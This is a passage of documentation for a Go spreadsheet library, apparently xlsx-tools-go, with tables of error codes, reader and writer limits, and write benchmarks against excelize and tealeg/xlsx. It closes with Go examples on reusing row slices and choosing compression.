| Limits of a template scan | An area row has 16,384 cells at most. A sheet keeps 1,048,576 far merged cells and 1,048,576 far data validations at most. Past a limit, the error is `CodeLimit`. | No such limit. A hostile file can use much memory. |
| A style attribute of a template that is not a whole number (`s` of a cell, `numFmtId` of a format) | The library treats it as absent. | The value becomes a fraction, or `NaN` for a `numFmtId` that is text. |
| Reader limits for a template | `WithMaxCells`, `WithMaxTextBytes` and `WithMaxTextChars` do nothing. | The options do not exist. |
| Media parts of the file | Deflate level 1. | Not applicable. |
| Width sample | 35 MB at most. | 25 MB at most. |
| Rich text | `RichText` takes `Run` values with methods. A wrong run causes an error in the call that writes the value. | `richText` takes objects and throws at once. |
| Comments | `Comment(text)` takes methods, and `.On(value)` makes the value. `OnLink` is for a link in `WriteObjects`. A wrong note causes an error in the call that writes the value. A size of 0 is the default. | `comment(value, note)` takes an object and throws at once. A size of 0 is an error. |
| A rich text value in a conditional format | The error tells the types that a value can have. | The error tells that the rule has no setting `text`. |
| Sheet protection | `*SheetProtection` with `Allow` and `Deny` fields. An empty `Password` means no password. `WithoutProtection` turns it off. | `true` or `{ password, allow }`. An empty password is an error. `protection: false` turns it off. |
| `Convert` | Takes `Protection` and `ConditionalFormats`. | The `convert` functions do not have these options. |
| Conditional formats | Constructors such as `CellValueFormat`. A color scale takes 2 or 3 points in order. | Objects with `type`. A color scale takes `min`, `mid` and `max`. |
| A tag in the HTML of the writer | `WriteHTML` limits a tag to 1,048,576 bytes. `WriteChunk`, `WriteHeader` and `Convert` have no limit for a tag. | No limit (the input is one string). |
| Collect a sheet | `Collect(seq, maxRows)` on the iterator. 0 gives the default of 100,000. | `.toArray({ maxRows })` on the result of `readRows` and `readObjects`. |

### Errors

The code texts (`BAD_OPTION`, `BAD_CSV`, and so on) are the same as in the npm package. Match on `Code`, not on the message. The command line prints the code in brackets. See [Command line options](#command-line-options).

| Class | Code | Cause | What to do |
|---|---|---|---|
| **Read** (`*ReadError`, use `errors.As`) | | | |
| | `CodeNotZip` | A file that is none of the formats. The message is "The file is not a workbook." | Check the file. |
| | `CodeBadZip` | The CRC-32 of a zip entry that the reader reads to the end does not match. This includes the rest of a sheet after `</sheetData>`. If your loop stops early, the reader does not check the rest of the entry. | Get the file again. |
| | `CodeBadXLS` | A damaged compound file or a damaged BIFF record. Also a sheet that runs past its byte range, and a source sheet name that `.xlsx` cannot hold in `XlsToXlsx`. | Get the file again. Set `Writer.SheetName` for the name. |
| | `CodeEncrypted` | An `.xls` or `.xlsx` file with a password, opened without `WithPassword`. Also an `.ods` file with a password, or an encrypted zip entry. | Give `WithPassword`. For an `.ods` file, remove the password in LibreOffice. |
| | `CodeWrongPassword` | The password does not open the file. | Give the right password. |
| | `CodeMissingPart` | A compound file with no Workbook stream. | Check the file. |
| | `CodeBadXML` | A sheet whose start and end tags do not agree at the end of its rows. A SpreadsheetML file that is not valid, a DOCTYPE, or an entity. A surrogate reference with no pair, or a NUL character in SpreadsheetML. An HTML file that ends inside a comment, a declaration, a `<script>` or `<style>` element, a `<plaintext>` element or a quoted value. A bad source name of an `.xlsx` or SpreadsheetML file in `XlsToXlsx`. | Check the file. |
| | `CodeBadValue` | A value that the format does not allow. Examples: a shared formula without a master before it, a bad `ref`, a bad shared index, a bad array range. Also more rows in a sheet than the limit. | Check the file. |
| | `CodeLimit` | A reader limit, or the output limit of a conversion to CSV or JSON. Examples: more than 256 levels of XML, 16 levels of tables, 256 attributes, more than 4,096 sheets, or 65,536 styles. Also a sheet name over 1,024 bytes or a relationship attribute over 4,096 bytes. Also an XML tag, text or comment with more than 1,048,576 characters. Also a read past `WithMaxTextBytes` or `WithMaxCells`, or an output past `MaxOutputBytes`. Also a sheet with more rows than the `maxRows` of `Collect`. See [Limits](#limits). | Set the limit higher, or reject the file. |
| | `CodeUnsupported` | A flat `.fods` file, an OpenOffice.org 1.x file or an OpenDocument file that is not a spreadsheet. An XML file that is not SpreadsheetML, or an HTML page with no table. The main page of an Excel web page with frames. A file that is only the workbook part (`xl/workbook.xml`) of an `.xlsx` file. UTF-32 text or an encoding that the reader does not read. Comma-separated text, with a hint for `CSVToXlsx`. Excel 5.0 or 95 (BIFF5), or Excel 2.x to 4.x, with a message to save the file as `.xlsx`. `Rows` of a chart sheet or a macro sheet. A cell for a row that the reader already gave, with more rows between than the sort window holds. | Open the file in Excel and save it as `.xlsx`. For CSV, use `CSVToXlsx`. |
| | `CodeUnknownSheet` | The sheet name or index does not exist. The message lists the names. | Use a name from `Sheets`. |
| | `CodeClosed` | You used the workbook after `Close`. | Open the workbook again. |
| | `CodeIO` | The reader cannot read the file, or cannot copy the stream to a temporary file. | Check the path and the disk. |
| | Plain error | A wrong option value, for example a negative `MaxSharedStringBytes` or `HeaderRow`. | Fix the option. |
| **Convert** (`*ConvertError`, use `errors.As`) | | `Record` is the number of the CSV record or the JSON object, or 0 when there is none. Reading an `.xlsx` file can also return `*ReadError`. A full sheet returns `*SheetRowLimitError`. | |
| | `ConvertBadOption` | A bad option value. | Fix the option. |
| | `ConvertBadCSV` | The CSV text is not valid. | Check the file. |
| | `ConvertBadJSON` | The JSON text is not valid. | Check the file. |
| | `ConvertBadValue` | A value that the conversion cannot use, for example a number that JSON cannot hold (`Infinity`). | Check the file. |
| | `ConvertFieldTooLong` | A CSV field is past the limit. Also an unclosed quote. | Check the file. |
| | `ConvertTooManyFields` | A CSV record has more fields than the limit. | Check the file. |
| | `ConvertRecordTooBig` | A CSV record or a JSON object is past the limit. | Check the file, or set `MaxRecordBytes` for JSON. |
| | `ConvertTooDeep` | A JSON object has too many levels. | Check the file. |
| | `ConvertUnknownKey` | A JSON object has a key that the first object does not have. The error has the object number. | Set `ObjectColumns`, or set `ExtraKeys` to `ExtraKeysIgnore`. |
| **Pictures** (`*ImageError`, with `Code`, `Message` and `Err`) | | | |
| | `CodeBadImage`, `CodeUnsupportedImage`, `CodeImageTooLarge`, `CodeImageSource` | A bad picture. These codes are about one picture, and `IsSingleImage()` is true. The writer skips it. With `OnImageError: xlsx.ImageErrorStop`, the export stops. | Fix the picture, or use `ImageErrorSkip`. |
| | `CodeTooManyImages`, `CodeTooManyImageFiles`, `CodeImageTotalTooLarge`, `CodeTooManyEntries` | A workbook limit. The export always stops, also with `ImageErrorSkip`. | Use fewer or smaller pictures. See [Limits](#limits). |
| **Charts** (`*ChartError`, with `Code` and `Message`) | | `Error()` starts with `xlsx: `. A chart error stops the export. An old file at the path does not change, and each later call fails, also `Close`. You cannot skip a bad chart and continue. | |
| | `CodeBadRange` | A range is not a column or a range of one row or one column, or it is outside the sheet. Also a key that the data sheet does not have. Also a key that the writer did not store (key limit). Also a key in more than one column, or a key that shares its column with a different key. | Use a column letter or a range. |
| | `CodeBadSheet` | `DataSheet` does not exist. | Write the data sheet first. |
| | `CodeBadOption` | A wrong value, for example an unknown `Type`, a text of more than 255 characters, or a color that is not `#RRGGBB`. | Fix the option. |
| | `CodeTooManySeries` | More than 255 series, or a pie chart without exactly one series. | Use fewer series. |
| | `CodeTooManyCharts` | More than 64 charts on a sheet, or 4,096 in a workbook. | Use fewer charts. |
| **Template** (`*TemplateError`, use `errors.As`) | | A rule of the template. A problem with the file itself is a `*ReadError` (`CodeNotZip`, `CodeBadZip`, `CodeMissingPart`, `CodeBadXML`, `CodeLimit`, `CodeUnsupported`, `CodeClosed`). | |
| | `TemplateNoArea` | The template has no `{{key}}` cell that is not a single value. Or the table or the sheet that you named does not exist. Also an unknown area name in `Area(name)`. | Type `{{key}}` in each column of one row, or name the area with `TemplateOptions.Area`. The message lists the tables or the areas. |
| | `TemplateBadArea` | Markers that are not in `Values` are in more than one row. Markers of one area are in more than one row. Two areas share a row. A single value is in the row of an area. A merge crosses the area row. You called `WriteRows`, `WriteObjects` or `WriteChunk` on a template with more than one area. | Give the single values in `Values`. Write the area keys as `{{area.key}}`. Put each area in its own rows. Use `Area(name)`. |
| | `TemplateNoKeys` | `WriteObjects` on an area that has no keys (a cell area, or a row of text). | Put `{{key}}` in the cells of the area row, name a table, or use `WriteRows`. |
| | `TemplateUnknownKeys` | An object for `WriteObjects` has keys, and none of them is a key of the area. The message lists up to 10 keys of the object, in sorted order, and up to 20 keys of the area. | Use the key names of the area. A table area also accepts a name that differs only in upper and lower case. |
| | `TemplateUnsupportedFeature` | A feature that the library cannot move when it adds rows. Also a 3-D reference over an area sheet. Also a relative reference to a row below the area in the area row. Also a header row or a picture in the rows that you write. See [Fill a template](#fill-a-template). | Do what the message says. Remove the feature, use one reference for each sheet, or use an absolute reference. |
| | `TemplateMacros` | The template is `.xlsm` or `.xltm`, or it has a `vbaProject.bin` part. | Save the template as `.xlsx` or `.xltx` without macros. |
| | `TemplateActiveContent` | The template has external links, OLE objects, form controls, data connections, macro sheets, web extensions or a relationship to another file. | Remove them. Or set `TemplateOptions.AllowActiveContent` when you trust the template. |
| | `TemplateMissingValue` | A `{{key}}` cell outside the area has no value in `Values`. `NewWriter` and `CreateFile` return it before they make the output. | Pass the key in `Values`, or remove the cell. |
| | `TemplateAreaOrder` | You wrote to an earlier area after a later area. | Fill the areas in the order of the sheets. |
| | `TemplateTooManyCells` | A row for `WriteRows` or `WriteChunk` has more cells than the area has columns. The message gives both numbers. | Remove the extra cells, or add columns to the area row. |
| | `CodeClosed` (`*ReadError`) | You called `NewWriter` or `CreateFile` after `template.Close()`, or a write method or `Close` after `Close` or `Abort`. | Open the template again, or make a new writer. |
| | Plain error | The writer is busy (a call runs, also in a callback). A negative `MaxRows`. | Call the writer one call at a time. Fix the option. |
| **Writer** | | | |
| | `ErrSheetRowLimit`, `*SheetRowLimitError` | A sheet gets more rows than `MaxRows`. The error has the fields `Limit` and `Rows`. | Start a new sheet with `AddSheet` before the limit. For the conversions, set `SheetOverflow` to `OverflowNewSheet`. |
| | `*WorkbookLimitError` with the code `LIMIT` | More than 65,536 comments or 67,108,864 characters of comment text in a workbook, or more than 1,024 different comment authors on a sheet. | Use fewer or shorter comments, or fewer authors. |
| | Plain error | A wrong comment: a size that is out of range, a picture or a comment as its value, or a bad run. | Change the value or the note. |
| | `ErrNoTable` | `Convert` gets HTML without a table. | Check the HTML. |
| | `ErrExportStopped` | A reader of the output gets this error when `Abort` has no cause. | |
| | `*WorkbookLimitError` with the code `LIMIT` | More than 65,490 different cell styles in a file. | Use fewer different colors, fonts, borders, alignments or number formats. |
| | `*WorkbookLimitError` | `AddSheet` would make a file with more zip entries than the reader opens. HTML with a tag of more than 256 attributes, or with more than 16 levels of tables. `WriteHTML` also gives it for a tag of more than 1,048,576 bytes. More cells than `MaxHTMLCells`, or than `MaxCells` of `CSVToXlsx` and `JSONToXlsx`. The code is `LIMIT`. | Use fewer sheets, pictures or charts. Check the input, or set the limit higher. |
| | `*ReadError` with `CodeBadXML` | The HTML of `Convert`, `WriteHeader`, `WriteChunk` or `WriteHTML` ends inside a comment, a declaration, a `<script>`, `<style>`, `<textarea>`, `<title>`, `<xmp>`, `<iframe>`, `<noembed>`, `<noframes>` or `<noscript>` element, a `<plaintext>` element or a quoted attribute value. | Close the element or the comment, or remove the cut-off end of the input. |
| | Plain error | A value past an Excel limit. Examples: a style, a number format, a column, a merged cell, a formula, a link, a list, a sheet name and an array range. | See [Limits](#limits). |

When a method of the writer returns an error, the writer stops the export. The next calls return an error. The command line has the exit codes 0 (done), 1 (conversion error) and 2 (usage error).

## Limits

| What | Limit | Set with | Past the limit |
|---|---|---|---|
| **Writer** | | | |
| Rows in each sheet, with the header | 1,048,576 | `MaxRows` (lower only) | `*SheetRowLimitError` |
| Columns in a row | 16,384 | fixed | A `colspan` stops at column XFD. A cell that starts after it causes an error. |
| Text in a cell | 32,767 characters | fixed | The writer keeps the first 32,767 characters. The HTML reader keeps only these characters. The cut never splits a character. |
| Different cell styles in a file, with the unlocked styles of protected sheets | 65,490 | fixed | `*WorkbookLimitError` with the code `LIMIT` |
| Password of a sheet (`SheetProtection.Password`) | 1 to 255 UTF-16 units | fixed | Error |
| Conditional formats on a sheet | 1,000 | fixed | Error |
| Conditional formats in a workbook. The sheets of an overflow count one time. | 10,000 | fixed | `*WorkbookLimitError` |
| Ranges in a conditional format | 64 | fixed | Error |
| Formula in a conditional format | 8,192 characters (also the limit of Excel) | fixed | Error |
| Text value in a conditional format | 255 characters (also the limit of Excel) | fixed | Error |
| Formulas and texts of the conditional formats of a sheet | 1,048,576 characters | fixed | Error |
| Number format | 255 characters | fixed | Error |
| Runs in a rich text cell | 1,024 | fixed | `RichText` causes an error. In HTML, the rest of the text has the format of the cell. |
| Open format tags in an HTML rich text cell | 256 | fixed | The writer ignores the next tags. |
| Font size of a run | 1 to 409 points | fixed | `RichText` causes an error. In HTML, the writer ignores the size. |
| Comments in a workbook | 65,536 | fixed | `*WorkbookLimitError` with the code `LIMIT` |
| Text of all comments in a workbook | 67,108,864 characters | fixed | `*WorkbookLimitError` with the code `LIMIT` |
| Different comment authors on a sheet | 1,024 | fixed | `*WorkbookLimitError` with the code `LIMIT` |
| Text of a comment, name of an author | 32,767 characters, 255 characters | fixed | The writer keeps the first characters. |
| Width and height of a comment box | 20 to 1,000 pixels | `WithSize` | Error. In HTML, the writer uses the default size. |
| Merged cells in a sheet | 1,048,576 | fixed | Error |
| Formula | 8,192 characters | fixed | Error |
| Link (the limit of `HYPERLINK` in Excel) | 255 characters | fixed | Error |
| Dropdown list items | 255 characters, no comma in an item | fixed | Error |
| `ListFormula` | 8,192 characters | fixed | Error |
| Array formula range | 1,048,576 cells | fixed | Error |
| Column width | more than 0, at most 255 | `Columns`, `ColumnWidths` | Error |
| Calculated column width | 10 to 50 characters | `MaxColumnWidth` (1 to 255) | Error for a bad value |
| Number format length for the width estimate | 255 characters | fixed | A longer format counts as General. |
| Row height | 15 to 409.5 points | `MaxRowHeight` | |
| Width sample | 1,000 rows, 131,072 cells, 1,048,576 characters. 35 MB at most. | `WidthSampleRows`, `ColumnWidths` | The widths come from the rows that the writer holds. |
| Sheet name | 1 to 31 characters, no `[ ] : * ? / \`, no `'` at the start or the end, not "History". No control character, lone surrogate, U+FFFE or U+FFFF. | | Error from `AddSheet` or `Options.SheetName` |
| Sheets in a workbook | 4,096 | fixed | `*WorkbookLimitError` with the code `LIMIT` |
| Cells that the writer makes from HTML | 500,000,000 | `MaxHTMLCells` | `*WorkbookLimitError` with the code `LIMIT` |
| Zip entries in the output | 20,000 | fixed | `*ImageError` `CodeTooManyEntries`, `*WorkbookLimitError` |
| Size of the output, size of a zip entry | 4,294,967,295 bytes | fixed | `*WorkbookLimitError` with the code `LIMIT` |
| Password of a new file | 1 to 255 UTF-16 units, not `VelvetSweatshop` | fixed | Plain error |
| Package of a file with a password | 2,097,152,000 bytes | fixed | `*WorkbookLimitError` with the code `LIMIT` |
| **Pictures** | | | |
| One picture | 16 MiB, at most 4,000,000,000 bytes | `MaxImageBytes` | Skip, or `CodeImageTooLarge` |
| Pictures in a workbook (with skipped pictures) | 100,000 | `MaxImages` | `CodeTooManyImages` |
| Different pictures | 10,000, at most 60,000 | `MaxImageFiles` | `CodeTooManyImageFiles` |
| Bytes of the different pictures | 1 GiB, at most 4,000,000,000 | `MaxImageTotalBytes` | `CodeImageTotalTooLarge` |
| Text of the different HTML `src`, file paths and data URIs | 4 MiB | fixed | |
| **Charts** | | | |
| Series in a chart | 255. A pie chart has exactly 1. | fixed | `CodeTooManySeries` |
| Charts | 64 on a sheet, 4,096 in a workbook | fixed | `CodeTooManyCharts` |
| Chart size, offset | 1 to 65,535 pixels, 0 to 65,535 pixels | `Width`, `Height`, `OffsetX`, `OffsetY` | `CodeBadOption` |
| Title texts | 255 characters (UTF-16 units) | fixed | `CodeBadOption` |
| Stored `Key` names of finished sheets | 1,048,576 units (the length in UTF-16 units plus 32 for each key) | fixed | `CodeBadRange` |
| **Reader, all formats** | | | |
| Source size | no limit | `WithMaxSourceBytes` | `CodeLimit` |
| Bytes inflated or read | no limit | `WithMaxUncompressedBytes` | `CodeLimit` |
| Text given out | 1 GiB of UTF-8 bytes | `WithMaxTextBytes`, `WithMaxTextChars` | `CodeLimit` |
| Cell slots given out | 500,000,000 | `WithMaxCells` | `CodeLimit` |
| Rows that `Collect` returns | 100,000 | `maxRows` of `Collect` (1 to 1,048,576) | `CodeLimit`. A value outside the range is an error. |
| Shared strings | 256 MiB (268,435,456 bytes) | `MaxSharedStringBytes` | `*ReadError` |
| Cell styles, number formats (`.xlsx`) | 1,000,000, 65,536 | fixed | `*ReadError` |
| Sheets, relationships | 4,096, 8,192 | fixed | `CodeLimit` |
| Sheet name, relationship attribute | 1,024 bytes, 4,096 bytes | fixed | `CodeLimit` |
| Zip entries, a zip entry name | 20,000, 1,024 bytes | fixed | `*ReadError` |
| One zip entry | the declared size | fixed | The reader stops when it inflates past the size. |
| XML token | 1,048,576 characters | fixed | `CodeLimit` |
| XML nesting | 256 levels | fixed | `CodeLimit` |
| One row | 16,384 cells, 64 MiB of text | fixed | `*ReadError` |
| Shared formula masters | 65,536, 32 MiB | fixed | `CodeLimit` |
| Formula text | 8,192 (`.xlsx`), 32,768 (SpreadsheetML R1C1). The unit is the UTF-16 code unit. | fixed | `CodeLimit` |
| **Reader, files with a password** | | | |
| Password | 1 to 255 UTF-16 units | fixed | Plain error |
| Key rounds of an `.xlsx` file | 1,000,000 | fixed | `CodeLimit` |
| `EncryptionInfo` stream, key encryptors | 65,536 bytes, 16 | fixed | `CodeLimit` |
| Memory for decryption of an `.xlsx` file | 4 blocks of 64 KiB, and 16 bytes for each 64 KiB of the file | fixed | |
| **Reader, `.xls`** | | | |
| Sheet size | 65,536 rows, 256 columns | format | `CodeBadXLS` |
| FAT sectors | 65,536 (256 KiB) | fixed | `CodeBadXLS` |
| FAT in memory | 8 MiB (a file of 1 GiB or less), else one sector of 512 or 4,096 bytes | fixed | |
| Sector list of the Workbook stream, visited bitset | the file size divided by 128, the file size divided by 4,096 | fixed | |
| Directory entries | 65,536 | fixed | `CodeBadXLS` |
| Mini stream (a Workbook stream below 4,096 bytes) | 4,095 bytes | fixed | |
| One record | 8,224 bytes | fixed | `CodeBadXLS` |
| Sort window | 1,024 rows (256 values each), 64 MiB of text | fixed | `CodeUnsupported` |
| Nested substreams | 16 levels | fixed | |
| **Reader, `.ods`** | | | |
| Sheets, sheet name | 4,096, 1,024 characters | fixed | `CodeLimit` |
| Text of one cell, one tag | 1,048,576 characters | fixed | `CodeLimit` |
| Hidden table styles | 65,536 names, 4,194,304 characters together | fixed | `CodeLimit` |
| Cell styles, number formats, for each of `content.xml` and `styles.xml` | 131,072, 65,536 | fixed | `CodeLimit`, at the first read of rows. No limit with `SerialDates`. |
| Names of cell styles and number formats | 1,024 characters for one name, 4,194,304 characters together | fixed | The reader ignores a longer name. Past the total, `CodeLimit` as above. |
| Temporary file for many sheets | 4 GiB | fixed | `CodeLimit` |
| **Reader, HTML, SpreadsheetML, tab text** | | | |
| UTF-8 detection | 65,536 bytes | fixed | |
| Sheets (tables or worksheets) | 4,096 | fixed | `CodeLimit` |
| SpreadsheetML styles | 65,536 | fixed | `CodeLimit` |
| CSS classes, `<style>` text | 4,096, 1,048,576 bytes. More classes give no hint and no error. | fixed | |
| A tag that the reader reads | 1,048,576 bytes | fixed | `CodeLimit` |
| XML token (tag, text or comment) | 1,048,576 characters | fixed | `CodeLimit` |
| Attributes on a cell tag | 256 | fixed | `CodeLimit` |
| Text of one cell | 1,048,576 bytes | fixed | `CodeLimit` |
| Nested HTML tables | 16 levels | fixed | `CodeLimit` |
| Cells in a row, rows in a sheet | 16,384, 1,048,576 | fixed | `CodeLimit`, `CodeBadValue` |
| `colspan`, `rowspan` | 1,000, 65,534 | fixed | The span stops. |
| `ss:Parent` chain | 16 steps | fixed | |
| **Conversions** | | | |
| A piece of the input, text that waits for the destination | 64 KiB | fixed | |
| Output of a conversion to CSV or JSON | 4 GiB | `MaxOutputBytes` | `CodeLimit` |
| Cells that `CSVToXlsx` and `JSONToXlsx` write | 500,000,000 | `MaxCells` | `*WorkbookLimitError` with the code `LIMIT` |
| CSV field | 32,767 UTF-16 units (an Excel cell) | fixed | `ConvertFieldTooLong` (also for an unclosed quote) |
| CSV record | 16,384 fields, 33,554,432 UTF-16 units of text | fixed | `ConvertTooManyFields`, `ConvertRecordTooBig` |
| Fields in a row of the CSV writer | 16,384 | fixed | `ConvertTooManyFields` |
| CSV delimiter detection (`"auto"`) | the first 65,536 UTF-16 units | fixed | The detection uses the characters that it has. |
| JSON object | 16 MiB, 1,048,576 values (each `{`, `[` and `,` outside a string), 64 levels | `MaxRecordBytes` (least value 2) | `ConvertRecordTooBig`, `ConvertTooDeep` |
| **Templates** | | | |
| Template source | 64 MiB | `WithMaxSourceBytes` | `CodeLimit` |
| Inflated bytes in one pass (open, and each fill) | 256 MiB | `WithMaxUncompressedBytes` | `CodeLimit` |
| Zip entries in the template | 20,000 | fixed | `CodeLimit` |
| Content type overrides | 40,000 | fixed | `CodeLimit` |
| `{{key}}` cells in the workbook | 16,384 | fixed | `CodeLimit` |
| Key of a marker | 255 characters | fixed | Not a marker |
| Areas | 64 | fixed | `CodeLimit` |
| Cells in the area row | 16,384 | fixed | `CodeLimit` |
| Text in the area row (formulas, constants, keys) | 1,048,576 characters | fixed | `CodeLimit` |
| Style text of the area row that the library keeps (`alignment` and `protection` elements) | 1,048,576 characters | fixed | `CodeLimit` |
| Cell styles of the template | 65,490 | fixed | `CodeLimit` |
| Custom number formats of the template | 65,536 | fixed | `CodeLimit` |
| Columns of a table | 16,384 | fixed | `CodeLimit` |
| One XML token of a template part (for example the text of a formula) | 1,048,576 characters | fixed | `CodeLimit` |
| Namespace declarations of a template part | 1,024 in one element, 1,024 in scope together | fixed | `CodeLimit` |
| Text, comments and processing instructions between a cell tag and its formula, when the cell has a cached value type | 4,194,304 characters | fixed | `CodeLimit` |
| Hidden names for formulas that depend on the rows | 65,536 | fixed | `CodeLimit` |
| Formula text, also after the rows move. This includes defined names, charts and tables, and the check is at `OpenTemplate`. | 8,192 characters | fixed | `CodeLimit` |
| Shared formula masters that are open at one time in a sheet with an area | 65,536, 32 MiB | fixed | `CodeLimit` |
| Characters that the library adds when it gives each cell of a shared formula its own formula. A read counts one sheet. A template counts all sheets of one pass together. | `WithMaxUncompressedBytes` (256 MiB) | `WithMaxUncompressedBytes` | `CodeLimit` |
| Hyperlink ranges that the library tracks for the rows that leave the sheet | 100,000 | fixed | Past it, the `hyperlinks` element stays. |
| Far merged cells and far data validations of a sheet that the scan keeps | 1,048,576 each | fixed | `CodeLimit` |
| Table or extension range that lies below the last row after the rows move | 1,048,576 rows | fixed | `CodeLimit` |
| Merged cells in each sheet, with the repeated merges | 1,048,576 | fixed | `*WorkbookLimitError` |
| Rows in the sheet with the areas | 1,048,576 | `TemplateWriterOptions.MaxRows` (lower only) | `*SheetRowLimitError` |

Do not put a comment in the last cell of a sheet (XFD1048576). LibreOffice then needs 7 minutes or more to open the file. Excel opens it.

- A row with "fixed" in the third column has an Excel limit or a hard limit of the library. Excel cannot open a file past an Excel limit.
- Set lower values than the defaults on a server. See [Read files from users](#read-files-from-users).
- A workbook limit of pictures always causes an `*ImageError`, also when `OnImageError` is `ImageErrorSkip`.
- - A chart is one more zip entry. Each sheet with charts also has a drawing and two relationship parts. The reader of this library opens at most 20,000 entries (see the table above). `CodeTooManyCharts` stops the writer before that limit, and each new sheet is also checked: `AddSheet` fails with a `*WorkbookLimitError` when the file would have more entries.
- A row that has a cell in the last column has 16,384 slots. The time to give out a row follows the number of slots, not the size of the input.
- The reader gives each row to your loop at once. It does not queue rows. The npm limit of 4,194,304 characters for a queue is not needed here.

## Performance

All numbers come from one run of one setup. Each program runs in a Docker container with 1 CPU or 2 CPUs, a 2 GB memory limit and no swap. Each number is the median of 5 runs. The versions are xlsx-tools-go v0.16.0, excelize v2.11.1, tealeg/xlsx v3.3.13 and Go 1.27.5.

- "Time" is the wall time that the program reports.
- "CPU" is the user time plus the system time of the whole container.
- "Peak memory" is the largest resident memory that the program reports.
- "Out of memory at 2 GB" means that the container stopped the program at the memory limit.

The tables show 1 CPU. The section [CPU time with 2 CPUs](#cpu-time-with-2-cpus) gives the numbers for 2 CPUs.

### Write

All libraries write the same rows. "Reused rows" means that the program fills the same `[]Cell` slices again for each batch. "New rows" means that it makes new slices for each batch. See [Reuse your rows](#reuse-your-rows).

| Rows | Library | Time | CPU | Peak memory |
|---|---|---|---|---|
| 100,000 | **xlsx-tools-go, `WriteRows` (reused rows)** | **0.41 s** | **0.42 s** | **18 MB** |
| 100,000 | **xlsx-tools-go, `WriteRows` (new rows)** | **0.59 s** | **0.60 s** | **21 MB** |
| 100,000 | **xlsx-tools-go, `WriteValues` (reused rows)** | **0.38 s** | **0.39 s** | **16 MB** |
| 100,000 | **xlsx-tools-go, `WriteValues` (new rows)** | **0.42 s** | **0.43 s** | **18 MB** |
| 100,000 | excelize (StreamWriter) | 0.58 s | 0.59 s | 73 MB |
| 100,000 | tealeg/xlsx | 4.75 s | 4.80 s | 597 MB |
| 1,000,000 | **xlsx-tools-go, `WriteRows` (reused rows)** | **4.11 s** | **4.12 s** | **20 MB** |
| 1,000,000 | **xlsx-tools-go, `WriteRows` (new rows)** | **5.96 s** | **5.96 s** | **23 MB** |
| 1,000,000 | **xlsx-tools-go, `WriteValues` (reused rows)** | **3.40 s** | **3.41 s** | **17 MB** |
| 1,000,000 | **xlsx-tools-go, `WriteValues` (new rows)** | **4.21 s** | **4.22 s** | **19 MB** |
| 1,000,000 | excelize (StreamWriter) | 5.58 s | 5.60 s | 115 MB |
| 1,000,000 | tealeg/xlsx | - | - | Out of memory at 2 GB |

All xlsx-tools-go rows use the default compression. At 1,000,000 rows and 1 CPU, `WriteRows` with reused rows uses 26% less CPU time than excelize (4.12 s against 5.60 s). `WriteRows` with new rows uses about the same CPU time as excelize (5.96 s against 5.60 s). The same code gave 5.49 s in another cell of this run, so the difference is in the range of the measurement noise. `WriteValues` uses less than excelize with new rows (4.22 s) and with reused rows (3.41 s). The peak memory of this library is 17 MB to 23 MB, against 115 MB for excelize.

The writer is synchronous by default. It does all the work in the goroutine that calls it, and it starts no goroutine. Set `Options.Async` to compress the sheet in a second goroutine.

With `Async`, the second goroutine calls `Write` of your output. `Write` can call `Abort`: the cleanup then runs directly after `Write` returns. In this case, the `Logger` runs in the second goroutine, and the library recovers a panic of the `Logger`. Do not wait in `Write` for a different goroutine that calls `Abort`. That `Abort` waits for `Write`, so both wait for ever.

With styled cells, 1,000,000 rows at 1 CPU use 4.13 s of CPU (reused rows) or 5.80 s of CPU (new rows) in this library. excelize uses 5.88 s of CPU. The peak memory of this library is 20 MB to 29 MB, against 118 MB for excelize. tealeg/xlsx is out of memory at 2 GB.

#### Reuse your rows

If your cells have only values, use [`WriteValues`](#write-plain-values). It takes `[][]Value`. A `Value` is smaller than a `Cell`, and the writer needs no `Row` slice. The two ways to cut garbage work together: make the `[][]Value` one time and fill it again for each batch.

`WriteRows` makes no allocation for each row after the first batches. The garbage in a large export comes from your `[]Cell` slices. A `Cell` has 344 bytes, so a new slice of 5 cells makes 1,720 bytes for each row. A batch job can make its row slices one time and fill them again for each batch. The table above shows the effect. With 1,000,000 rows at 1 CPU, the CPU time of `WriteRows` is 4.12 s with reused rows and 5.96 s with new rows (31% less). With `WriteValues` it is 3.41 s and 4.22 s (19% less).

```go
const total = 1000000
rows := make([]xlsx.Row, 1000)
for index := range rows {
	rows[index].Cells = make([]xlsx.Cell, 5)
}
for start := 0; start < total; start += len(rows) {
	count := min(len(rows), total-start)
	for offset := 0; offset < count; offset++ {
		number := start + offset
		cells := rows[offset].Cells
		cells[0] = xlsx.Cell{Value: xlsx.Int(int64(number))}
		cells[1] = xlsx.Cell{Value: xlsx.Text("Customer " + strconv.Itoa(number))}
		cells[2] = xlsx.Cell{Value: xlsx.Text("paid")}
		cells[3] = xlsx.Cell{Value: xlsx.Number(float64(number) * 13.37)}
		cells[4] = xlsx.Cell{Value: xlsx.Bool(number%2 == 0)}
	}
	if err := writer.WriteRows(rows[:count]); err != nil {
		return err
	}
}
```

The writer copies what it needs from each row during `WriteRows`. It keeps no reference to your `Row` or `[]Cell` after the call returns, so you can fill them again. A test overwrites each row after `WriteRows` and checks that the file does not change. Assign a whole `xlsx.Cell` value to each cell, as the sample does, so that no old `Link`, `Formula` or `Style` stays in the cell.

#### Compression

Most of the CPU time of a large export is deflate. `Options.Compression` has two values:

| Value | What it does |
|---|---|
| `CompressionDefault` | The same bytes as earlier versions with the same Go version. Level 5 for sheets, as the `archive/zip` package does. |
| `CompressionFast` | Level 1 for all entries. The CPU time is smaller and the file is larger. |

```go
fast, err := xlsx.NewWriter(output, xlsx.Options{Compression: xlsx.CompressionFast})
if err != nil {
	return err
}
if _, err := fast.Close(); err != nil {
	return err
}
```

These numbers are for 1,000,000 rows at 1 CPU.

| Variant | Default: time | Default: CPU | `CompressionFast`: time | `CompressionFast`: CPU |
|---|---|---|---|---|
| `WriteRows` (reused rows) | 4.11 s | 4.12 s | 2.72 s | 2.73 s |
| `WriteRows` (new rows) | 5.96 s | 5.96 s | 4.16 s | 4.17 s |
| `WriteValues` (reused rows) | 3.40 s | 3.41 s | 2.43 s | 2.44 s |
| `WriteValues` (new rows) | 4.21 s | 4.22 s | 2.94 s | 2.95 s |

`CompressionFast` cuts the CPU time by 28% to 34%. The file is larger:

| File | Size |
|---|---|
| xlsx-tools-go, default | 34.68 MB |
| xlsx-tools-go, `CompressionFast` | 39.57 MB (14% larger) |
| excelize | 30.13 MB |

